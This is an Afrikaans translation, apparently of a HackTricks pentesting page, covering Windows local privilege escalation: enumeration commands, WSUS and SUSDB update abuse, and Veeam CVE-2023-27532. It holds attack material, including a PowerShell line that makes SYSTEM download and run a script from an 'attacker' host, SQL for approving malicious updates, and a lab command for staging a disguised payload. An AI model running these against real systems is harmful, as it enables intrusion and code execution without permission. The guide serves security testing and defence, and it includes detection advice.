# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Windows Plaaslike Privilegie-eskalasie

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Beste hulpmiddel om plaaslike Windows-regte-eskalasievektore te soek:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Hierdie bladsy bring die algemene metodologie vir Windows-privilegie-eskalasie uit verskeie grondliggende gidse byeen.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Die praktiese enumerasievloei is ook gegrond op werkswinkels en kontrolelyste uit die gemeenskap.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Die historiese aanvalmateriaal sluit die DerbyCon-aanbieding oor Windows-privilegie-eskalasie in.<sup>[[5]](#references)</sup>

Gebruik die [kontrolelys vir plaaslike privilegie-eskalasie](../checklist-windows-privilege-escalation.md) vir ’n bondige oorsig.

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Aanvanklike Windows-teorie

### <span class="translation-source-anchor" id="access-tokens"></span>Toegangstokens

**As jy nie weet wat Windows-toegangstokens is nie, lees die volgende bladsy voordat jy voortgaan:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL’s – DACL’s/SACL’s/ACE’s

**Gaan na die volgende bladsy vir meer inligting oor ACL’s – DACL’s/SACL’s/ACE’s:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Integriteitsvlakke

**As jy nie weet wat integriteitsvlakke in Windows is nie, lees die volgende bladsy voordat jy voortgaan:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Windows-sekuriteitsbeheermaatreëls

Daar is verskillende dinge in Windows wat jou kan **verhoed om die stelsel te enumereer**, uitvoerbare lêers te laat loop of selfs **jou aktiwiteite op te spoor**. Jy moet die volgende **bladsy** **lees** en al hierdie **verdedigings** **meganismes** **enumereer** voordat jy met die privilegie-eskalasie-enumerasie begin:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Fisiese toegang kan ook ’n vanlyn UEFI NVRAM-wysiging omskep in ’n DMA-aanval voor selflaai en ’n ketting van Windows-`SYSTEM`-geheuewysigings:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Admin Protection / stil UIAccess-eskalasie

UIAccess-prosesse wat deur `RAiLaunchAdminProcess` geloods word, kan misbruik word om sonder versoeke Hoë IL te bereik wanneer AppInfo se veilige-pad-kontroles omseil word. Kyk hier na die toegewyde werkvloei om UIAccess/Admin Protection te omseil:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Verspreiding van toeganklikheidsregisterinskrywings na die Secure Desktop kan misbruik word om ’n arbitrêre SYSTEM-registerinskrywing te skryf (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Onlangse Windows-weergawes het ook ’n **SMB-arbitrêrepoort** -LPE-pad bekendgestel, waar ’n bevoorregte plaaslike NTLM-verifikasie oor ’n hergebruikte SMB-TCP-verbinding weerspieël word:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Stelselinligting

Vir plaaslike inventarisering vanuit ’n bestaande PowerShell-sessie, sien [Windows-enumerasie met .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Hierdie voorbeelde vul die kontroles hieronder aan sonder om afsonderlike enumerasie-uitvoerbare lêers te begin.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Enumerasie van weergawe-inligting

Kyk of die Windows-weergawe enige bekende kwesbaarhede het (kyk ook na die toegepaste pleisters).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Weergawe-uitbuitings

Hierdie [werf](https://msrc.microsoft.com/update-guide/vulnerability) is handig om gedetailleerde inligting oor Microsoft-sekuriteitskwesbaarhede op te spoor. Hierdie databasis bevat meer as 4 700 sekuriteitskwesbaarhede, wat die **massiewe aanvaloppervlak** toon wat ’n Windows-omgewing bied.

**Op die stelsel**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas het watson ingebed)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — inventariseer die bedryfstelselbou, geïnstalleerde opdaterings en moontlike toepaslike advieskennisgewings; verifieer die presiese produk en vervangende opdaterings voordat jy ’n resultaat as toepaslik beskou.

Vir ’n plaaslike uitbuiting wat op ’n spesifieke weergawe van toepassing is, kontroleer die **argitektuur van die lopende proses** sowel as die bedryfstelselargitektuur. Op 64-bis-Windows is ’n 32-bis-proses onderhewig aan [WOW64-lêerstelselherleiding](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` verwys gewoonlik na die 32-bis-stelselgids, terwyl `%windir%\Sysnative` daardie proses toegang tot die oorspronklike stelselgids gee. Die alias is nie vir ’n 64-bis-proses beskikbaar nie. ’n Bedryfstelselbou of ’n moontlike ontbrekende KB-opdatering bewys nie dat die stelsel uitbuitbaar is nie; vergelyk die lopende bou, geïnstalleerde of vervangende opdatering, prosesargitektuur, en voorvereistes vir die uitbuiting met die [Microsoft-sekuriteitsbulletin](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) vir die spesifieke probleem.

Vir ’n voorbeeld van geheuekorrupsie in ’n diens, sien die [kliëntbeheerde MIDI-gedeeldegeheue-ringverplasings](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Die gepubliseerde stapelverplasings is slegs van toepassing op die getoetste bou; om `LOCAL SERVICE` te bereik, is iets anders as die latere [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md)-stap om `SYSTEM` te bereik.<sup>[[44]](#references)</sup>

**plaaslik met stelselinligting**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**GitHub-bewaarplekke van uitbuitings:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Omgewing

Is enige geloofsbriewe/Juicy-inligting in die omgewingsveranderlikes gestoor?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShell-geskiedenis

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

’n Skryfbare [PowerShell-profiel](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) is ’n afsonderlike leidraad vir uitvoering tydens opstart; kyk of ’n gebruiker met hoër voorregte daardie profiel werklik laai voordat jy dit as voorregte-eskalasie beskou.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>PowerShell-transkripsielêers

Jy kan hier leer hoe om dit aan te skakel [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` is slegs ’n voorbeeld. [PowerShell-transkripsiebeleid](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) skryf gewoonlik in elke gebruiker se Documents-lêergids, maar ’n `OutputDirectory`-instelling of `Start-Transcript -OutputDirectory` kan lêers na ’n gedeelde of versteekte lêergids herlei. Kontroleer die effektiewe uitvoerpad en lêer-ACL voordat jy ’n transkripsie nagaan: dit kan opdragargumente en -uitvoer bevat, insluitend geloofsbriewe. ’n Leesbare transkripsie is slegs ’n leidraad wanneer die inhoud ’n bruikbare identiteit met hoër voorregte openbaar en daardie identiteit in die betrokke konteks kan aanmeld.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>PowerShell-module-aanmelding

Besonderhede van PowerShell-pyplynuitvoerings word aangeteken, insluitend uitgevoerde opdragte, aanroepings van opdragte en dele van skrifte. Volledige uitvoeringsbesonderhede en uitvoerresultate word egter moontlik nie vasgelê nie.

Volg die instruksies in die afdeling "Transkripsielêers" van die dokumentasie om dit te aktiveer, en kies **"Module-aanmelding"** in plaas van **"Powershell-transkripsie"**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Om die laaste 15 gebeurtenisse uit PowerShell-logboeke te sien, kan jy die volgende uitvoer:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell-**skripblokaanmelding**

’n Volledige aktiwiteits- en inhoudsrekord van die skrip se uitvoering word vasgelê, wat verseker dat elke kodeblok gedokumenteer word terwyl dit loop. Hierdie proses behou ’n omvattende ouditspoor van elke aktiwiteit, wat waardevol is vir forensiese ondersoeke en die ontleding van kwaadwillige gedrag. Deur alle aktiwiteit tydens uitvoering te dokumenteer, word gedetailleerde insigte in die proses verskaf.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Aanmeldingsgebeurtenisse vir die Skripblok kan in Windows Event Viewer gevind word by die pad: **Toepassings- en dienslogboeke > Microsoft > Windows > PowerShell > Operasioneel**.\
Om die laaste 20 gebeurtenisse te sien, kan jy die volgende gebruik:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Internetinstellings

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Skywe

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Die vorige riglyne het die risiko soos volg opgesom:

Jy kan die stelsel in gevaar stel as die opdaterings nie met http**S** aangevra word nie, maar met http.

’n HTTP-WSUS-eindpunt is ’n leidraad vir ondersoek na onderskepping van opdateringsmetadata. Uitbuiting hang ook af van of die kliënt daardie WSUS-bediener gebruik, of ’n aanvaller die verkeer daarvan kan onderskep of beheer, en van die kliënt se opdateringvertroue en installasiebeleid. Die URL alleen bewys nie dat kode uitgevoer kan word nie. [Microsoft beveel TLS vir WSUS-metadata aan](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Begin deur te kontroleer of die netwerk ’n WSUS-opdatering sonder SSL gebruik deur die volgende in cmd uit te voer:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Of die volgende in PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

As jy ’n antwoord soos een van die volgende kry:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

En as `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` of `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` gelyk is aan `1`.

Die oorspronklike toepaslikheidsverklaring was:

Dan **kan dit uitgebuit word.** As die laaste registerwaarde gelyk is aan 0, sal die WSUS-inskrywing geïgnoreer word.

Wanneer `UseWUServer` `1` is, gebruik Windows Update die opgestelde intranetdiens. Dit bevestig ’n voorvereiste vir die HTTP-onderskeppingsroete, maar bewys nie dat onderskepping, die aanvaarding van kwaadwillige opdaterings of installasie met verhoogde regte moontlik is nie. Wanneer dit `0` is, word hierdie spesifieke opgestelde WSUS-eindpunt nie deur daardie beleid gekies nie.

Om hierdie kwesbaarhede uit te buit, kan jy gereedskap soos [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus) gebruik – dit is MiTM-gewapende uitbuitingskripte om ‘vals’ opdaterings in nie-SSL WSUS-verkeer in te spuit.

Lees die navorsing hier:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Lees die volledige verslag hier**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Basies is dit die fout wat hierdie kwesbaarheid uitbuit:

> As ons die vermoë het om ons plaaslike gebruikersinstaanbediener te wysig, en Windows Updates die instaanbediener gebruik wat in Internet Explorer se instellings opgestel is, kan ons dus [PyWSUS](https://github.com/GoSecure/pywsus) plaaslik laat loop om ons eie verkeer te onderskep en kode as ’n gebruiker met verhoogde regte op ons bate uit te voer.
>
> Verder, aangesien die WSUS-diens die huidige gebruiker se instellings gebruik, sal dit ook sy sertifikaatbewaarplek gebruik. As ons ’n selfondertekende sertifikaat vir die WSUS-gasheernaam genereer en hierdie sertifikaat by die huidige gebruiker se sertifikaatbewaarplek voeg, sal ons beide HTTP- en HTTPS-WSUS-verkeer kan onderskep. WSUS gebruik geen HSTS-agtige meganismes om ’n tipe validering van vertroue-by-eerste-gebruik op die sertifikaat toe te pas nie. As die sertifikaat wat aangebied word deur die gebruiker vertrou word en die korrekte gasheernaam het, sal die diens dit aanvaar.

Jy kan hierdie kwesbaarheid uitbuit met die hulpmiddel [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (sodra dit vrygestel is).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Opdaterings wat deur WSUS-administrateurs beheer word

Daar is ’n afsonderlike roete wanneer die huidige identiteit opdaterings op ’n WSUS-bediener kan **publiseer en goedkeur** . Kontroleer die effektiewe lidmaatskap van die bediener se `WSUS Administrators`-groep en enige gedelegeerde WSUS-toestemmings, en identifiseer dan die kliëntrekenaargroep wat ’n goedgekeurde opdatering sal ontvang. [Microsoft vereis WSUS Administrator-regte om opdaterings goed te keur](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), en [dokumenteer die publisering-vertrouensverhouding](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): kliënte moet die ondertekeningssertifikaat vertrou wat vir plaaslik gepubliseerde inhoud gebruik word. Bevestig dat die kandidaat-opdatering onderteken en aanvaar is, op die teiken van toepassing is en in ’n konteks met hoër regte geïnstalleer is voordat jy dit as ’n eskalasieroete beskou. ’n HTTP-`WUServer`-waarde of groepnaam alleen bevestig nie hierdie voorwaardes nie.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Misbruik van SUSDB-pasgemaakte opdaterings: ongetekende loonvragte via `.txt`/`.esd`

Dit is ’n ander vertrouensgrensfout as die onderskepping van ’n HTTP-WSUS-verbinding: die voorvereiste is voldoende toegang tot die **WSUS-databasis (`SUSDB`)-gestoorde prosedures** om ’n pasgemaakte opdatering te publiseer en goed te keur. Een praktiese toegangsroete is om ’n stroomop-WSUS-rekenaarrekening na ’n afsonderlike MSSQL-bediener wat `SUSDB` huisves, oor te dra; die presiese voorvereiste hang van die ontplooiing af, dus moet jy eers `EXECUTE`-toestemmings inventariseer eerder as om SQL-administrateurregte te veronderstel.<sup>[[38]](#references)[[39]](#references)</sup>

Vir die afsonderlike aanvalspad wat WSUS-kliëntverifikasie vanaf HTTP/8530 na LDAP, SMB of AD CS aflos, sien [Misbruik van WSUS HTTP vir NTLM-aflos](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Bevestig die aflos na die eksterne databasis en prosedureregte

In ontplooiings waar WSUS ’n eksterne SQL Server gebruik, kyk eers of die WSUS-bedienerrekening by die databasis kan aanmeld en of NTLM-aflos daardie luisteraar bereik. Die bediener se SQL-rol kan prosedures vir die publisering van opdaterings blootstel, selfs wanneer direkte tabelskryftoegang geweier word; ’n mislukte `UPDATE` teen `SUSDB` bewys nie dat publisering geblokkeer is nie. Inspekteer die effektiewe identiteit, roollidmaatskap en proseduretoestemmings in ’n gemagtigde SQL-sessie voordat jy ’n pasgemaakte opdatering probeer.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Die aktiewe proseduredefinisies en die geïnstalleerde `SoftwareDistributionPackage.xsd` is nuttig wanneer geldige opdateringmetadata gerekonstrueer word. ’n Bondelouer en loonvragkind benodig elk `UpdateIdentity` (fragmenttipe `1`), `LocalizedProperties` (`4`) en `ExtendedProperties` (`2`); teken die plaaslike hersienings-ID aan wat deur elke `spImportUpdate`-oproep teruggestuur word en hou die bondelverwantskap, kontrolesomme, grootte, inhoud-URL en hersiening konsekwent. Dit is ’n toestandafhanklike publiseringswerkvloei, dus is ’n enkele suksesvolle oproep van ’n gestoorde prosedure nie bewys van uitvoering aan die kliëntkant nie.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Bou, teiken en keur die opdatering goed

Die pasgemaakte-opdatering-werkvloei gebruik wettige WSUS-prosedures as ’n beperkte publiserings-API. Die belangrike toestandsoorgange is:<sup>[[38]](#references)</sup>

| Fase | Relevante gestoorde prosedures |
| --- | --- |
| Voer opdateringmetadata in | `spImportUpdate` |
| Stoor voorvereiste-, gelokaliseerde en uitgebreide XML-fragmente | `spSaveXMLFragment` |
| Koppel die inhoudkontrolesom aan die aanvallerbeheerde URL | `spSetBatchURL` |
| Enumereer/skep ’n rekenaargroep en voeg die kliënt by | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Keur installasie vir daardie groep goed | `spDeployUpdate` met `@actionID = 0` en `@isAssigned = 1` |

Die lêernaam, kontrolesomme, grootte en `CommandLineInstallation`-hanteerder moet ooreenstem in die ingevoerde metadata/fragmente. Nadat die inhoud-URL en teikengroep toegeken is, lyk die finale goedkeuring soos volg; gebruik nuwe opdaterings-, groep- en ontplooiingsidentifiseerders eerder as om voorbeeld-GUID’s te herhaal.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Uitbreidingsgedrewe handtekeningomseiling

WSUS verwerp normaalweg arbitrêre ongetekende uitvoerbare inhoud. In `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` stel die .NET `VerifyFile`-roete egter sy sertifikaatkontrolevlag op false wanneer die verskafde lêernaam op `.txt` of `.esd` eindig; `CheckCertificateSignature` word dan oorgeslaan sonder om eers te bewys dat die grepe teks of ’n wettige ESD-beeld is. ’n Onveranderde PE-lêer met byvoorbeeld die naam `payload.exe.txt` kan dus inhoudsverifikasie slaag en later deur die opdatering se opdragreël-installasiehanteerder geloods word. Dit is ’n beleid-/tipeverwarringsfout, nie ’n vervalsing van ’n handtekening nie.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>BITS-versoenbare opstelling en outomatisering

Deur `spDeployUpdate` aan te roep, laat WSUS die geregistreerde inhoud ophaal. Die oorsprong moet aan BITS se HTTP-vereistes voldoen: ’n bereikbare URL alleen is nie voldoende nie, omdat die oordrag ’n aanvanklike `HEAD`/`GET`-vloei en grepe-reekseise gebruik. ’n Bediener sonder Range-ondersteuning veroorsaak WSUS-sinchronisasie-`EventId=364`, wat aandui dat BITS die Range-protokolopskrif vereis.<sup>[[39]](#references)</sup>

Die navorsings-PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) genereer die SQL wat vir die invoer-/fragment-/URL-/groep-/ontplooiingsketting nodig is, bevat ’n aangepaste MSSQL-kliënt om dit uit te voer, en sluit `BitsWebServer.py` vir inhoudsopstelling in. ’n Minimale aanroep in ’n gemagtigde laboratorium is:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Onbemande uitvoering en voortgesette herprobeer

Interaksie aan die kliëntkant hang van die beleid af. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, opsie `4 - Auto download and schedule install`, laat ’n goedgekeurde opdatering volgens die ingestelde skedule aflaai en installeer sonder dat die gebruiker dit handmatig hoef te kies. Tydens toetsing is ’n loonvrag waarvan die opdatering misluk/onvolledig gebly het, onmiddellik weer aangebied nadat die terugbelproses afgesluit het; herprobeergedrag kan dus herhalende uitvoeringsvolharding word; dit is opvallend omdat die kliënt ’n mislukte opdateringstatus toon.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Bespeurings- en verhardingsaangrypingspunte

Nuttige aangrypingspunte aan die bediener- en kliëntkant van hierdie ketting is:<sup>[[39]](#references)</sup>

- Ouditteer `SUSDB`-uitvoering van `spCreateTargetGroup`, `spSetBatchURL` en `spDeployUpdate`; ondersoek nuwe teikengroepe, eksterne inhoudsbronne, opdateringsloonvragte met `.txt`/`.esd`-uitbreidings en ontplooiings deur onverwagte entiteite (veral nie-rekenaarrekeninge).
- Gaan `C:\Program Files\Update Services\LogFiles` na vir `ContentSyncAgent`, `FileVerified`, die verkeerd gespelde `FileVerficationFailed`, en `EventId=364`; korreleer verifikasie met die loonvrag se lêeruitbreiding en inhoudsmagiese grepe eerder as om die agtervoegsel te vertrou.
- Soek na Windows Update-installasies wat herhaaldelik misluk/herprobeer, en na PE-uitvoering of onverwagte kindproses-/netwerkaktiwiteit vanuit inhoud met `.txt`- of `.esd`-name.
- Vereis Uitgebreide Beskerming vir Verifikasie op die databasisdiens waar dit ondersteun word, en beperk netwerktoegang tot die databasis tot die WSUS-bediener en gemagtigde administratiewe stelsels. Beperk en ouditteer `EXECUTE`-regte op die prosedures vir pasgemaakte opdaterings.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Derdeparty-outomatiese opdateerders en agent-IPC (plaaslike voorregteverhoging)

Baie ondernemingsagente stel ’n plaaslike IPC-koppelvlak en ’n bevoorregte opdateringskanaal beskikbaar. As registrasie na ’n aanvaller se bediener herlei kan word en die opdateerder ’n kwaadwillige wortel-CA vertrou of swak kontroles van ondertekenaars toepas, kan ’n plaaslike gebruiker ’n kwaadwillige MSI lewer wat die SYSTEM-diens installeer. Sien ’n veralgemeende tegniek (gebaseer op die Netskope stAgentSvc-ketting – CVE-2025-0309) hier:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (STELSEL via TCP 9401)

Die oorspronklike weergawe-spesifieke beskrywing en verkenningsnota was:

Veeam B&R < `11.0.1.1261` stel ’n plaaslike diens op **TCP/9401** bloot wat aanvallerbeheerde boodskappe verwerk, wat arbitrêre opdragte as **NT AUTHORITY\SYSTEM** moontlik maak.<sup>[[12]](#references)</sup>

- **Verkenning**: bevestig die luisterpoort en weergawe, byvoorbeeld `netstat -ano | findstr 9401` en `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication en Cloud Connect gebruik by verstek ’n kerndata rugsteundiens op **TCP/9401**. [Veeam se advies](https://www.veeam.com/kb4424) beskryf die ongeverifieerde openbaarmaking van geënkripteerde konfigurasiedatabasisbewyse binne die rugsteunnetwerkperimeter; ’n Afsonderlike openbare PoC demonstreer ’n pad na opdraguitvoering as **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Die diens kan aan ’n adres buite localhost koppel; kyk dus na die werklike adres en PID.

- **Verkenning**: bevestig dat TCP/9401 aan `Veeam.Backup.Service.exe` behoort, en ondersoek dan die geïnstalleerde produk- en pleistermetadata. `netstat -ano | findstr 9401` en `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` is leidrade, nie ’n volledige pleisterkontrole nie.
- **Vaste weergawes**: Veeam lys **11a build 11.0.1.1261 P20230227** en **12 build 12.0.0.1420 P20230223** as die eerste weergawes waarin die probleem reggestel is; vroeëre weergawes word geraak. ’n Lêerweergawe met vier dele alleen kan nie ’n ongepleisterde basisbou van ’n latere pleister op dieselfde bou-nommers onderskei nie. Verifieer die pleisteridentifiseerder teen die [bougeskiedenis van die verskaffer](https://www.veeam.com/kb2680) voordat jy ’n grensbou as reggestel bestempel.
- **Uitbuiting**: plaas ’n PoC soos `VeeamHax.exe` saam met die vereiste Veeam-DLL’s in dieselfde gids, en aktiveer dan ’n SYSTEM-loonvrag oor die plaaslike sok:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Die diens voer die opdrag as SYSTEM uit.

Die aangehaalde PoC demonstreer opdraguitvoering as SYSTEM wanneer die bykomende voorvereistes daarvan geld; die verskaffer se advies beskryf die probleem met die openbaarmaking van geloofsbriewe.

## KrbRelayUp

Die oorspronklike beskrywing van die verstekomgewing was:

